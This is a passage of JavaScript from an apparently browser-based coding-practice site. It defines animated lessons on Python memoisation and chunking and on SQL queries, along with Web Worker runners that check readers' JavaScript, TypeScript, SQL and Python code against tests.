      ['[1, 2, 3, 4, 5, 6] in O(len(a) + len(b)) without sorting.',2300,['set','out',{ok:1}],['hush','mira'],['jump','mira'],['party']]]};
})());

pfAdd('py-memoize',(()=>{
  const I={cache:pfFrame(20,24,250,150,'cache'),nm:pfText(300,40,'fib.__name__ → "fib" (functools.wraps)',{size:14,col:'mute'}),
    e1:pfText(34,56,'(1,) → 1',{size:16,op:0}),e0:pfText(34,82,'(0,) → 0',{size:16,op:0}),e2:pfText(34,108,'(2,) → 1',{size:16,op:0}),e3:pfText(34,134,'(3,) → 2',{size:16,op:0}),e4:pfText(150,56,'(4,) → 3',{size:16,op:0}),
    call:pfText(300,80,'',{size:18})};
  return{title:'Watch the wrapper cache fib',sub:'@memoize def fib(n). The wrapper checks its cache before calling the real fib.',
    cast:{w:{name:'wrapper',col:'acc',glasses:1,x:340},f:{name:'fib',col:'coral',hat:1,x:520}},items:I,
    steps:[['Every call goes through the wrapper first. Its cache is keyed by the argument tuple.',1900],
      ['fib(4) needs fib(3) and fib(2). fib(3) needs fib(2) and fib(1)…',1700,['set','call',{t:'fib(4)'}],['say','f','I need smaller ones.']],
      ['The smallest ones are worked out first and saved: (1,) and (0,).',1500,['show','e1'],['show','e0'],['say','w','Saved.'],['hush','f']],
      ['(2,) = 1 + 0 = 1. Saved.',1200,['show','e2']],
      ['(3,) = 1 + 1 = 2. Saved.',1200,['show','e3']],
      ['fib(4) needs fib(2) again. It is in the cache, so the real fib is not called.',1700,['set','e2',{hl:1}],['say','w','Cached!'],['nod','w']],
      ['(4,) = 2 + 1 = 3. Saved.',1200,['set','e2',{hl:0}],['show','e4'],['hush','w']],
      ['Calling fib(4) again returns 3 straight from the cache.',1600,['set','e4',{hl:1}],['say','w','3, instantly.'],['say','f','Zzz…']],
      ['Each n is worked out once, so fib(80) is fast. wraps keeps the name and docstring.',2400,['set','e4',{hl:0}],['hush','w'],['hush','f'],['party']]]};
})());

pfAdd('py-chunked',(()=>{
  const I={src:pfText(20,26,'range(7)',{col:'mute',size:14}),ch:pfFrame(200,120,180,58,'chunk'),yl:pfFrame(420,24,210,150,'yielded')};
  for(let i=0;i<7;i++)I['n'+i]=pfChip(40+i*48,52,String(i),{size:17});
  const slot=k=>230+k*58,row=(r,k)=>[450+k*52,60+r*40];
  const st=[['chunked reads one item at a time and fills a chunk of 3.',1800]];
  const add=(i,k)=>st.push([`Read ${i}.`,700,['move','n'+i,slot(k),149,40]]);
  const yld=(ids,r,cap)=>st.push([cap,1300,['say','pax','yield!'],['jump','pax'],['set','ch',{ok:1}],...ids.map((id,k)=>['move','n'+id,row(r,k)[0],row(r,k)[1],30])],['',300,['set','ch',{ok:0}],['hush','pax']]);
  add(0,0);add(1,1);add(2,2);yld([0,1,2],0,'The chunk is full: yield [0, 1, 2], then start a new one.');
  add(3,0);add(4,1);add(5,2);yld([3,4,5],1,'Full again: yield [3, 4, 5].');
  add(6,0);st.push(['The iterable runs out with one item in the chunk.',1200,['say','pax','No more items.']]);
  yld([6],2,'The last, shorter chunk is yielded too: [6].');
  st.push(['Only what is needed is read, so it works on an endless iterable too.',2300,['party']]);
  return{title:'Watch Pax pack items into chunks',sub:'list(chunked(range(7), 3)) gives [[0, 1, 2], [3, 4, 5], [6]].',
    cast:{pax:{name:'Pax packs',col:'teal',x:290,by:255,bx:-170}},items:I,steps:st};
})());

// ---------- SQL ----------
pfAdd('sql-second-salary',(()=>{
  const R=[['Asha',90000],['Ravi',75000],['Meera',90000],['John',60000]],I={res:pfText(20,240,'',{size:18,bold:1}),q:pfText(300,26,'',{size:15,col:'mute'})};
  R.forEach(([n,s],i)=>{I['r'+i]=pfBox(20,40+i*42,`${n} · ${s}`,{w:200,h:34,size:15});});
  [90000,75000,60000].forEach((s,i)=>{I['d'+i]=pfChip(380,60+i*46,String(s),{op:0,size:17});});I.dup=pfChip(380,60,'90000',{op:0,size:17});
  return{title:'Watch Sal find the second highest salary',sub:'SELECT DISTINCT salary … ORDER BY salary DESC LIMIT 1 OFFSET 1.',
    cast:{sal:{name:'Sal sorts salaries',col:'teal',x:560,by:255,bx:-200}},items:I,
    steps:[['Two people earn 90000, so the second highest is not just the second row.',1900],
      ['DISTINCT keeps each salary once. The second 90000 disappears.',1700,['set','q',{t:'SELECT DISTINCT salary'}],['show','d0'],['show','d1'],['show','d2'],['show','dup'],['say','sal','One 90000 is enough.']],
      ['',900,['set','dup',{bad:1}],['hide','dup']],
      ['ORDER BY salary DESC: 90000, 75000, 60000.',1400,['set','q',{t:'ORDER BY salary DESC'}],['hush','sal']],
      ['OFFSET 1 skips the top one.',1300,['set','q',{t:'OFFSET 1'}],['set','d0',{bad:1}],['say','sal','Skip 90000.']],
      ['LIMIT 1 takes the next: 75000.',1400,['set','q',{t:'LIMIT 1'}],['set','d1',{ok:1}],['say','sal','75000!'],['jump','sal']],
      ['Wrapped in SELECT ( … ), a missing second salary gives one row with NULL, not no rows.',2400,['set','res',{t:'second_salary = 75000',ok:1}],['hush','sal'],['party']]]};
})());

pfAdd('sql-above-manager',(()=>{
  const E=[[1,'Asha',70000,3],[2,'Ravi',80000,4],[3,'Meera',60000,null],[4,'John',90000,null],[5,'Zoya',65000,3]],y=i=>24+i*36,I={res:pfText(20,240,'',{size:18,bold:1}),
    le:pfText(20,16,'e (employee)',{size:12,col:'mute'}),lm:pfText(390,16,'m (manager)',{size:12,col:'mute'})};
  E.forEach(([id,n,s,m],i)=>{I['e'+i]=pfBox(20,y(i),`${id} ${n} · ${s} · mgr ${m??'–'}`,{w:250,h:30,size:14});I['m'+i]=pfBox(390,y(i),`${id} ${n} · ${s}`,{w:180,h:30,size:14});
    if(m)I['l'+i]=pfLine(270,y(i)+15,390,y(m-1)+15,{col:'acc'});});
  const chk=(i,cap,say,ok)=>[[cap,1300,['set','e'+i,{hl:1}],['set','m'+(E[i][3]-1),{hl:1}],['set','l'+i,{draw:1}],['say','mo',say]],
    ['',800,['set','e'+i,ok?{hl:0,ok:1}:{hl:0,bad:1}],['set','m'+(E[i][3]-1),{hl:0}],['set','l'+i,{op:ok?1:.25}],...(ok?[['nod','mo']]:[['shake','mo']])]];
  return{title:'Watch Mo compare each employee with their manager',sub:'A self join: employees e JOIN employees m ON e.manager_id = m.id.',
    cast:{mo:{name:'Mo compares',col:'teal',x:575,by:255,bx:-190}},items:I,
    steps:[['The same table is used twice: once as employees, once as managers.',1800],
      ...chk(0,'Asha (70000) has manager 3, Meera (60000).','70000 > 60000 ✓',1),
      ...chk(1,'Ravi (80000) has manager 4, John (90000).','80000 < 90000 ✗',0),
      ['Meera and John have no manager, so the inner JOIN drops them.',1500,['set','e2',{dim:1}],['set','e3',{dim:1}],['say','mo','No manager: skip.']],
      ...chk(4,'Zoya (65000) has manager 3, Meera (60000).','65000 > 60000 ✓',1),
      ['WHERE e.salary > m.salary keeps Asha and Zoya. ORDER BY name.',2400,['set','res',{t:'Asha, Zoya',ok:1}],['hush','mo'],['party']]]};
})());

pfAdd('sql-dept-summary',(()=>{
  const D=[['Engineering',20],['Sales',225],['Legal',430]],E=[['Asha 90000',0],['Ravi 75000',0],['Meera 60000',1],['John 81000',0]],I={},cnt=[0,0,0];
  D.forEach(([n,x],i)=>{I['d'+i]=pfFrame(x,76,190,124,n);I['s'+i]=pfText(x+95,226,'',{size:14,anchor:'middle'});I['v'+i]=pfText(x+95,250,'',{size:14,anchor:'middle'});});
  E.forEach(([t],i)=>{I['p'+i]=pfChip(80+i*150,32,t,{size:14});});
  const st=[['LEFT JOIN puts each employee under their department, and keeps every department.',1900]];
  E.forEach(([t,d],i)=>{const k=cnt[d]++;st.push([`${t.split(' ')[0]} joins ${D[d][0]}.`,1000,['walk','dot',D[d][1]+95],['move','p'+i,D[d][1]+95,104+k*34,40]]);});
  st.push(['GROUP BY: Engineering has 3 people, average (90000 + 75000 + 81000) / 3 = 82000.',1800,['set','s0',{t:'headcount 3',ok:1}],['set','v0',{t:'avg 82000',ok:1}],['set','d0',{ok:1}]],
    ['Sales has 1 person, average 60000.',1400,['set','s1',{t:'headcount 1',ok:1}],['set','v1',{t:'avg 60000',ok:1}],['set','d1',{ok:1}]],
    ['Legal has nobody. COUNT(e.id) counts no NULLs, so 0, and AVG is NULL.',1900,['set','s2',{t:'headcount 0',hl:1}],['set','v2',{t:'avg NULL',hl:1}],['say','dot','Still listed!']],
    ['Sorted by headcount, then name: Engineering, Sales, Legal.',2300,['hush','dot'],['party']]);
  return{title:'Watch Dot count people per department',sub:'departments LEFT JOIN employees, GROUP BY department, COUNT and AVG.',
    cast:{dot:{name:'Dot counts',col:'teal',x:115,by:330,bx:150}},h:400,gy:380,items:I,steps:st};
})());

pfAdd('sql-duplicate-emails',(()=>{
  const U=['a@x.com','b@x.com','a@x.com','c@x.com','b@x.com','a@x.com'],G={'a@x.com':20,'b@x.com':225,'c@x.com':430},c={'a@x.com':0,'b@x.com':0,'c@x.com':0},I={res:pfText(20,258,'',{size:16,bold:1})};
  Object.keys(G).forEach((e,i)=>{I['g'+i]=pfFrame(G[e],80,190,120,e);I['n'+i]=pfText(G[e]+95,224,'',{anchor:'middle',size:15});});
  U.forEach((e,i)=>{I['u'+i]=pfChip(56+i*104,34,e,{size:13});});
  const st=[['GROUP BY email puts rows with the same email together.',1800]];
  U.forEach((e,i)=>{const k=c[e]++;st.push([`Row ${i+1}: ${e}.`,750,['walk','gil',G[e]+95],['move','u'+i,G[e]+95,112+k*28,40]]);});
  st.push(['COUNT(*): a@x.com 3, b@x.com 2, c@x.com 1.',1600,['set','n0',{t:'times 3'}],['set','n1',{t:'times 2'}],['set','n2',{t:'times 1'}]],
    ['HAVING COUNT(*) > 1 keeps only the groups that repeat.',1700,['set','g0',{ok:1}],['set','g1',{ok:1}],['set','g2',{dim:1}],['say','gil','c@x.com is unique.']],
    ['Result: a@x.com (3) and b@x.com (2), sorted by email.',2300,['set','res',{t:'a@x.com · 3,  b@x.com · 2',ok:1}],['hush','gil'],['party']]);
  return{title:'Watch Gil group repeated emails',sub:'SELECT email, COUNT(*) AS times FROM users GROUP BY email HAVING COUNT(*) > 1.',
    cast:{gil:{name:'Gil groups',col:'teal',x:115,by:330,bx:150}},h:420,gy:400,items:I,steps:st};
})());

pfAdd('sql-no-orders',(()=>{
  const C=[[1,'Asha'],[2,'Ravi'],[3,'Meera'],[4,'John']],O=[[1,1],[2,3],[3,1]],y=i=>30+i*40,I={res:pfText(20,240,'',{size:18,bold:1})};
  C.forEach(([id,n],i)=>{I['c'+i]=pfBox(20,y(i),`${n} (id ${id})`,{w:180,h:32,size:15});});
  O.forEach(([id,c],i)=>{I['o'+i]=pfBox(420,y(i),`order ${id} · customer ${c}`,{w:210,h:32,size:14});});
  [[0,0],[0,2],[2,1]].forEach(([ci,oi])=>{I[`l${ci}${oi}`]=pfLine(200,y(ci)+16,420,y(oi)+16,{col:'acc'});});
  const chk=(i,links,cap,say,keep)=>[[cap,1400,['set','c'+i,{hl:1}],...links.map(oi=>['set',`l${i}${oi}`,{draw:1}]),...links.map(oi=>['set','o'+oi,{hl:1}]),['say','nia',say]],
    ['',800,['set','c'+i,keep?{hl:0,ok:1}:{hl:0,bad:1,dim:1}],...links.map(oi=>['set',`l${i}${oi}`,{op:0}]),...links.map(oi=>['set','o'+oi,{hl:0}]),...(keep?[['nod','nia']]:[['shake','nia']])]];
  return{title:'Watch Nia find customers who never ordered',sub:'WHERE NOT EXISTS (SELECT 1 FROM orders o WHERE o.customer_id = c.id).',
    cast:{nia:{name:'Nia checks orders',col:'teal',x:310,by:255,bx:150}},items:I,
    steps:[['For each customer, Nia asks: is there any order with this customer’s id?',1800],
      ...chk(0,[0,2],'Asha (1) has orders 1 and 3. An order exists: skip.','Has orders: skip',0),
      ...chk(1,[],'Ravi (2): no order has customer 2. Keep him.','None: keep!',1),
      ...chk(2,[1],'Meera (3) has order 2. Skip.','Has orders: skip',0),
      ...chk(3,[],'John (4): no orders. Keep him.','None: keep!',1),
      ['ORDER BY name: John, Ravi.',1700,['set','res',{t:'John, Ravi',ok:1}],['hush','nia'],['party']],
      ['Avoid NOT IN here: one NULL customer_id in orders makes NOT IN return no rows at all.',2400]]};
})());

pfAdd('sql-top-earner-dept',(()=>{
  const I={eng:pfFrame(20,24,290,170,'PARTITION BY Engineering'),sal:pfFrame(330,24,300,124,'PARTITION BY Sales'),res:pfText(20,240,'',{size:16,bold:1}),
    e0:pfBox(34,44,'Ravi · 75000',{w:200,h:34,size:15}),e1:pfBox(34,90,'Asha · 90000',{w:200,h:34,size:15}),e2:pfBox(34,136,'John · 90000',{w:200,h:34,size:15}),
    s0:pfBox(344,44,'Zoya · 55000',{w:200,h:34,size:15}),s1:pfBox(344,90,'Meera · 60000',{w:200,h:34,size:15})};
  ['r1','r2','r3','q1','q2'].forEach((id,i)=>{I[id]=pfText(i<3?262:572,[67,113,159,67,113][i],'',{size:16,bold:1,anchor:'middle'});});
  return{title:'Watch Ray rank salaries in each department',sub:'RANK() OVER (PARTITION BY dept_id ORDER BY salary DESC), then keep rank 1.',
    cast:{ray:{name:'Ray ranks',col:'teal',x:585,by:255,bx:-200}},items:I,
    steps:[['PARTITION BY splits the rows into one group per department. Each group is ranked on its own.',1900],
      ['ORDER BY salary DESC inside each group.',1500,['move','e0',34,136],['move','e1',34,44],['move','e2',34,90],['move','s0',344,90],['move','s1',344,44]],
      ['Asha and John tie at 90000, so RANK gives both 1. Ravi is 3, because RANK skips 2.',1900,['set','r1',{t:'1'}],['set','r2',{t:'1'}],['set','r3',{t:'3'}],['say','ray','A tie: both rank 1.']],
      ['In Sales, Meera is 1 and Zoya is 2.',1500,['set','q1',{t:'1'}],['set','q2',{t:'2'}],['hush','ray']],
      ['WHERE rnk = 1 keeps the top of each group, ties included.',1700,['set','e1',{ok:1}],['set','e2',{ok:1}],['set','s1',{ok:1}],['set','e0',{dim:1}],['set','s0',{dim:1}],['say','ray','Keep the 1s.']],
      ['Engineering: Asha and John. Sales: Meera. ROW_NUMBER would wrongly drop one of the tied pair.',2600,['set','res',{t:'Engineering Asha · Engineering John · Sales Meera',ok:1}],['hush','ray'],['party']]]};
})());

pfAdd('sql-running-total',(()=>{
  const O=[['01-01',100],['01-01',200],['01-02',150],['01-04',50],['01-04',25]],I={h1:pfText(295,28,'day',{size:14,col:'mute',anchor:'middle'}),h2:pfText(390,28,'daily',{size:14,col:'mute',anchor:'middle'}),h3:pfText(485,28,'running',{size:14,col:'mute',anchor:'middle'})};
  O.forEach(([d,a],i)=>{I['o'+i]=pfBox(20,40+i*38,`${d} · ${a}`,{w:150,h:30,size:14});});
  ['01-01','01-02','01-04'].forEach((d,i)=>{I['d'+i]=pfBox(250,40+i*46,d,{w:90,h:36,size:15});I['s'+i]=pfBox(350,40+i*46,'',{w:80,h:36,size:16});I['r'+i]=pfBox(440,40+i*46,'',{w:90,h:36,size:16});});
  return{title:'Watch Tess build a running total',sub:'SUM(amount) per day with GROUP BY, then SUM(SUM(amount)) OVER (ORDER BY day).',
    cast:{tess:{name:'Tess adds up',col:'teal',x:572,by:255,bx:-200}},items:I,
    steps:[['First GROUP BY day adds up each day’s orders.',1700],
      ['2024-01-01: 100 + 200 = 300.',1300,['set','o0',{hl:1}],['set','o1',{hl:1}],['set','s0',{t:'300',ok:1}]],
      ['2024-01-02: 150.',1100,['set','o0',{hl:0,dim:1}],['set','o1',{hl:0,dim:1}],['set','o2',{hl:1}],['set','s1',{t:'150',ok:1}]],
      ['2024-01-04: 50 + 25 = 75.',1200,['set','o2',{hl:0,dim:1}],['set','o3',{hl:1}],['set','o4',{hl:1}],['set','s2',{t:'75',ok:1}]],
      ['Now the window function runs over the grouped rows, in day order.',1500,['set','o3',{hl:0,dim:1}],['set','o4',{hl:0,dim:1}],['say','tess','Keep adding!']],
      ['Day 1: running = 300.',1100,['set','r0',{t:'300',hl:1}]],
      ['Day 2: 300 + 150 = 450.',1200,['set','r0',{hl:0}],['set','r1',{t:'450',hl:1}]],
      ['Day 3: 450 + 75 = 525.',1200,['set','r1',{hl:0}],['set','r2',{t:'525',hl:1}],['jump','tess']],
      ['GROUP BY runs first, then the window adds the daily totals in order.',2300,['set','r2',{hl:0}],['set','r0',{ok:1}],['set','r1',{ok:1}],['set','r2',{ok:1}],['hush','tess'],['party']]]};
})());
// Coding practice: runs the reader's code in the browser and checks it against tests.
// JavaScript runs in a Web Worker, so an endless loop can be stopped. TypeScript is checked by the real compiler
// (typescript 6, loaded once in its own worker) and then runs as JavaScript. Python uses the Pyodide worker from
// engine2.js. SQL runs on SQLite (sql.js) in a worker. Nothing is sent to a server.
const CXKEY='fe-code-v1';let CXS={};try{CXS=JSON.parse(localStorage.getItem(CXKEY)||'{}')||{}}catch(e){CXS={}}
const cxSave=()=>{try{localStorage.setItem(CXKEY,JSON.stringify(CXS))}catch(e){}};
const cxDone=()=>{const d={};for(const k in CXS)if(CXS[k]&&CXS[k].s)d[k]=1;return d;};
const TSV='6.0.3',SQLV='1.17.0';

// ---- Workers. Each is written as a normal function and started from its source text. ----
function cxJsWorker(){
  const say=(t,a)=>postMessage({t,a});let lines=0,size=0;
  const insp=(v,d,seen)=>{
    if(typeof v==='string')return d?JSON.stringify(v):v;
    if(typeof v==='function')return '[Function '+(v.name||'anonymous')+']';
    if(typeof v==='bigint')return v+'n';
    if(typeof v==='symbol')return v.toString();
    if(v===null||typeof v!=='object')return Object.is(v,-0)?'-0':String(v);
    if(seen.includes(v))return '[Circular]';
    if(d>4)return Array.isArray(v)?'[Array]':'[Object]';
    const s=seen.concat([v]),f=x=>insp(x,d+1,s);
    if(v instanceof Error)return v.name+': '+v.message;
    if(v instanceof Date)return isNaN(v)?'Invalid Date':v.toISOString();
    if(Array.isArray(v))return '['+v.map(f).join(', ')+']';
    if(v instanceof Map)return 'Map('+v.size+') {'+[...v].map(([k,x])=>f(k)+' => '+f(x)).join(', ')+'}';
    if(v instanceof Set)return 'Set('+v.size+') {'+[...v].map(f).join(', ')+'}';
    if(typeof v.then==='function')return 'Promise {…}';
    const c=v.constructor&&v.constructor.name;
    return (c&&c!=='Object'?c+' ':'')+'{'+Object.keys(v).map(k=>(/^[A-Za-z_$][\w$]*$/.test(k)?k:JSON.stringify(k))+': '+f(v[k])).join(', ')+'}';
  };
  const out=t=>(...a)=>{if(lines>=1500||size>=60000){if(lines<1e9){lines=1e9;say('error','Too much output. The rest is hidden.');}return;}const s=a.map(x=>insp(x,0,[])).join(' ');lines++;size+=s.length;say(t,s);};
  console.log=console.info=console.debug=console.table=out('log');console.warn=out('warn');console.error=out('error');
  self.addEventListener('error',e=>{e.preventDefault();say('error','Uncaught '+e.message);});
  self.addEventListener('unhandledrejection',e=>{e.preventDefault();const r=e.reason;say('error','Unhandled rejection: '+(r&&r.message!==undefined?r.message:insp(r,1,[])));});
  // Count live timers, so the compiler can wait for them before it says the code has finished.
  const ST=setTimeout,CT=clearTimeout,SI=setInterval,CI=clearInterval,live=new Set();let mainDone=false,ended=false;
  const check=()=>{if(mainDone&&!ended&&!live.size){ended=true;say('done');}};
  self.setTimeout=(f,ms,...a)=>{const id=ST(()=>{live.delete(id);try{if(typeof f==='function')f(...a);}finally{ST(check,0);}},ms);live.add(id);return id;};
  self.clearTimeout=id=>{live.delete(id);CT(id);ST(check,0);};
  self.setInterval=(f,ms,...a)=>{const id=SI(f,ms,...a);live.add(id);return id;};
  self.clearInterval=id=>{live.delete(id);CI(id);ST(check,0);};
  class Fail extends Error{}
  const same=(a,b)=>{
    if(Object.is(a,b))return true;
    if(typeof a!=='object'||typeof b!=='object'||!a||!b)return false;
    if(Array.isArray(a)!==Array.isArray(b))return false;
    if(a instanceof Date||b instanceof Date)return a instanceof Date&&b instanceof Date&&a.getTime()===b.getTime();
    const ka=Object.keys(a),kb=Object.keys(b);
    return ka.length===kb.length&&ka.every(k=>Object.prototype.hasOwnProperty.call(b,k)&&same(a[k],b[k]));
  };
  const T={
    eq(a,b,m){if(!same(a,b))throw new Fail((m?m+'. ':'')+'Expected '+insp(b,1,[])+', got '+insp(a,1,[]));},
    ok(c,m){if(!c)throw new Fail(m||'Expected true');},
    sleep:ms=>new Promise(r=>setTimeout(r,ms)),
    async rejects(p,part){let err,threw=false;try{await p;}catch(e){threw=true;err=e;}if(!threw)throw new Fail('Expected the promise to reject, but it resolved');const m=err&&err.message!==undefined?String(err.message):String(err);if(part&&!m.includes(part))throw new Fail('Expected the error to mention "'+part+'", got "'+m+'"');}
  };
  onmessage=async e=>{
    if(e.data.free){
      // The online compiler: run the code as the body of an async function, so await works at the top level.
      let run;try{run=new Function('return (async()=>{\n'+e.data.code+'\n})()');}
      catch(err){say('crash',(err&&err.name||'Error')+': '+(err&&err.message!==undefined?err.message:String(err)));return;}
      try{await run();}catch(err){say('error','Uncaught '+(err&&err.name||'Error')+': '+(err&&err.message!==undefined?err.message:insp(err,1,[])));}
      mainDone=true;ST(check,0);return;
    }
    const {code,tests}=e.data;let fns;
    try{fns=new Function(code+'\n;return ['+tests.map(c=>'async t=>{'+c+'\n}').join(',\n')+'];')();}
    catch(err){say('crash',(err&&err.name||'Error')+': '+(err&&err.message!==undefined?err.message:String(err)));return;}
    for(let i=0;i<fns.length;i++){
      let r;
      try{await Promise.race([fns[i](T),new Promise((_,no)=>setTimeout(()=>no(new Fail('This test took longer than 3 seconds')),3000))]);r={i,ok:true};}
      catch(err){r={i,ok:false,m:err instanceof Fail?err.message:(err&&err.name||'Error')+': '+(err&&err.message!==undefined?err.message:insp(err,1,[]))};}
      say('test',r);
    }
    say('done');
  };
}
function cxTsWorker(){
  const B='https://cdn.jsdelivr.net/npm/typescript@__TSV__/lib/';const libs={},parsed={};let ready=null;
  const lib=async n=>{if(n in libs)return;libs[n]=null;const r=await fetch(B+n);if(!r.ok)throw new Error('HTTP '+r.status+' for '+n);const s=await r.text();libs[n]=s;await Promise.all([...s.matchAll(/\/\/\/\s*<reference lib="([^"]+)"/g)].map(m=>lib('lib.'+m[1].toLowerCase()+'.d.ts')));};
  const init=()=>ready||(ready=(async()=>{importScripts(B+'typescript.js');await lib('lib.es2022.d.ts');})());
  onmessage=async e=>{
    const {id,code,types,prelude}=e.data;
    try{await init();}catch(err){ready=null;postMessage({id,fail:String(err&&err.message||err)});return;}
    const files={'/prelude.d.ts':prelude,'/main.ts':code,'/check.ts':types};
    const text=f=>files[f]!=null?files[f]:libs[f.slice(1)];
    const host={
      getSourceFile(f,lang){if(files[f]!=null)return ts.createSourceFile(f,files[f],lang);const s=libs[f.slice(1)];if(s==null)return undefined;return parsed[f]||(parsed[f]=ts.createSourceFile(f,s,lang));},
      getDefaultLibFileName:()=>'/lib.es2022.d.ts',writeFile(){},getCurrentDirectory:()=>'/',getDirectories:()=>[],
      fileExists:f=>text(f)!=null,readFile:f=>text(f),getCanonicalFileName:f=>f,useCaseSensitiveFileNames:()=>true,getNewLine:()=>'\n'};
    const prog=ts.createProgram(['/prelude.d.ts','/main.ts','/check.ts'],{target:ts.ScriptTarget.ES2022,lib:['lib.es2022.d.ts'],strict:true,noEmit:true,types:[]},host);
    const ds=ts.getPreEmitDiagnostics(prog).map(d=>{const p=d.file&&d.start!=null?d.file.getLineAndCharacterOfPosition(d.start):null;return {f:d.file?d.file.fileName:'',line:p?p.line+1:0,col:p?p.character+1:0,code:d.code,m:ts.flattenDiagnosticMessageText(d.messageText,'\n')};});
    const js=ts.transpileModule(code,{compilerOptions:{target:ts.ScriptTarget.ES2022}}).outputText;
    postMessage({id,ds,js});
  };
}
function cxSqlWorker(){
  const B='https://cdn.jsdelivr.net/npm/sql.js@__SQLV__/dist/';let SQL=null,ready=null;
  const init=()=>ready||(ready=(async()=>{importScripts(B+'sql-wasm.js');SQL=await initSqlJs({locateFile:f=>B+f});})());
  onmessage=async e=>{
    const {id,setup,sql}=e.data;
    try{await init();}catch(err){ready=null;postMessage({id,fail:String(err&&err.message||err)});return;}
    const db=new SQL.Database();
    try{
      db.exec(setup);
    }catch(err){db.close();postMessage({id,err:'The sample data failed to load: '+String(err&&err.message||err)});return;}
    let cols=[],rows=[];const sets=[];
    try{
      for(const st of db.iterateStatements(sql)){const c=st.getColumnNames(),r=[];while(st.step())r.push(st.get());if(c.length){cols=c;rows=r;sets.push({cols:c,rows:r});}else sets.push({changes:db.getRowsModified()});}
      postMessage({id,cols,rows,sets});
    }catch(err){postMessage({id,err:String(err&&err.message||err),sets});}
    finally{db.close();}
  };
}
const CXURL={};
const cxSrc=(k,f)=>CXURL[k]||(CXURL[k]=URL.createObjectURL(new Blob(['('+f.toString().replace('__TSV__',TSV).replace('__SQLV__',SQLV)+')()'],{type:'text/javascript'})));
// A worker that answers each request by id. It stays alive between runs, because loading TypeScript or SQLite is slow.
function cxRpc(k,f){
  let w=null,n=0;const wait={};
  const start=()=>{w=new Worker(cxSrc(k,f));w.onmessage=e=>{const d=e.data,r=wait[d.id];if(r){delete wait[d.id];r.ok(d);}};w.onerror=e=>{e.preventDefault();for(const i in wait){wait[i].ok({fail:e.message||'The worker failed to start'});delete wait[i];}w=null;};};
  return{call(msg){if(!w)start();const id=++n;return new Promise(ok=>{wait[id]={ok};w.postMessage(Object.assign({id},msg));});},
    stop(){if(w){w.terminate();w=null;}for(const i in wait){wait[i].ok({stopped:true});delete wait[i];}}};
}
const CXTS=cxRpc('ts',cxTsWorker),CXSQL=cxRpc('sql',cxSqlWorker);
const CX_PRELUDE=`type Equal<X, Y> = (<T>() => T extends X ? 1 : 2) extends (<T>() => T extends Y ? 1 : 2) ? true : false;
type Expect<T extends true> = T;
declare var console: { log(...a: any[]): void; info(...a: any[]): void; warn(...a: any[]): void; error(...a: any[]): void; table(...a: any[]): void };
declare function setTimeout(fn: (...a: any[]) => void, ms?: number, ...args: any[]): number;
declare function clearTimeout(id?: number): void;
declare function setInterval(fn: (...a: any[]) => void, ms?: number, ...args: any[]): number;
declare function clearInterval(id?: number): void;
declare function queueMicrotask(fn: () => void): void;
declare function structuredClone<T>(value: T): T;
`;

// Runs JavaScript (or compiled TypeScript) with the given test bodies. on(type, data) gets log, warn, error, test, crash and end.
function cxRunJs(code,tests,on){
  const w=new Worker(cxSrc('js',cxJsWorker));let over=false;
  const end=why=>{if(over)return;over=true;clearTimeout(tm);w.terminate();on('end',why);};
  const tm=setTimeout(()=>end('timeout'),Math.max(6000,tests.length*3200));
  w.onmessage=e=>{const d=e.data;if(over)return;if(d.t==='done')end('done');else if(d.t==='crash'){on('crash',d.a);end('crash');}else on(d.t,d.a);};
  w.onerror=e=>{e.preventDefault();if(!over){on('crash',e.message||'Error');end('crash');}};
  w.postMessage({code,tests});
  return()=>end('stopped');
}
// The online compiler's JavaScript run. on(type, data) gets log, warn, error, crash and end.
function cxRunFree(code,on){
  const w=new Worker(cxSrc('js',cxJsWorker));let over=false;
  const end=why=>{if(over)return;over=true;clearTimeout(tm);w.terminate();on('end',why);};
  const tm=setTimeout(()=>end('timeout'),10000);
  w.onmessage=e=>{const d=e.data;if(over)return;if(d.t==='done')end('done');else if(d.t==='crash'){on('crash',d.a);end('crash');}else on(d.t,d.a);};
  w.onerror=e=>{e.preventDefault();if(!over){on('crash',e.message||'Error');end('crash');}};
  w.postMessage({free:true,code});
  return()=>end('stopped');
}
// The test bodies a run uses: the examples for Run, all of them for Submit.
const cxPick=(list,all)=>(list||[]).filter(t=>all||t.ex);
// TypeScript: compile, check the type tests, then run the runtime tests.
async function cxCheckTs(p,code,all){
  const types=cxPick(p.types,all);let src='',ranges=[],line=1;
  types.forEach((t,i)=>{const n=t.c.split('\n').length;ranges.push([line,line+n-1,i]);src+=t.c+'\n';line+=n;});
  const r=await CXTS.call({code,types:src,prelude:CX_PRELUDE});
  if(r.fail||r.stopped)return r;
  const mine=r.ds.filter(d=>d.f==='/main.ts'),bad={};
  r.ds.filter(d=>d.f==='/check.ts').forEach(d=>{const g=ranges.find(x=>d.line>=x[0]&&d.line<=x[1]);if(g&&!bad[g[2]])bad[g[2]]=d.code===2578?'Expected a type error here, but the code was accepted.':d.code===2344&&/'false'.*'true'/.test(d.m)?'The types are not what this test expects.':d.m.split('\n')[0];});
  return{js:r.js,mine,types:types.map((t,i)=>({n:t.n,ok:!bad[i],m:bad[i]}))};
}
// Python: the reader's code, then each test as a function, then one line with the results.
function cxPyProgram(code,tests){
  const ind=s=>s.split('\n').map(l=>'    '+l).join('\n');
  return code+'\n\n'+`import json as _cx_json
_cx_res = []
def _cx_t(_cx_f):
    try:
        _cx_f()
        _cx_res.append([True, ""])
    except AssertionError as _cx_e:
        _cx_res.append([False, "Assertion failed" + (": " + str(_cx_e) if str(_cx_e) else "")])
    except Exception as _cx_e:
        _cx_res.append([False, type(_cx_e).__name__ + ": " + str(_cx_e)])
`+tests.map((t,i)=>`def _cx_f${i}():\n${ind(t.c)}\n_cx_t(_cx_f${i})\n`).join('')+`print("\\x01CXRES" + _cx_json.dumps(_cx_res))\n`;
}
function cxRunPy(code,tests,on){
  if(PYRUN){pyStop();PYRUN({t:'done'});}
  const p=pyWorker();let all='',over=false,timer=0;
  const end=why=>{if(over)return;over=true;clearTimeout(timer);PYRUN=null;on('end',why);};
  const go=()=>{on('status','Running…');p.w.postMessage(cxPyProgram(code,tests));timer=setTimeout(()=>{pyStop();end('timeout');},20000);};
  PYRUN=d=>{if(over)return;
    if(d.t==='ready')go();
    else if(d.t==='log'){all+=d.a;}
    else if(d.t==='error')on('error',d.a);
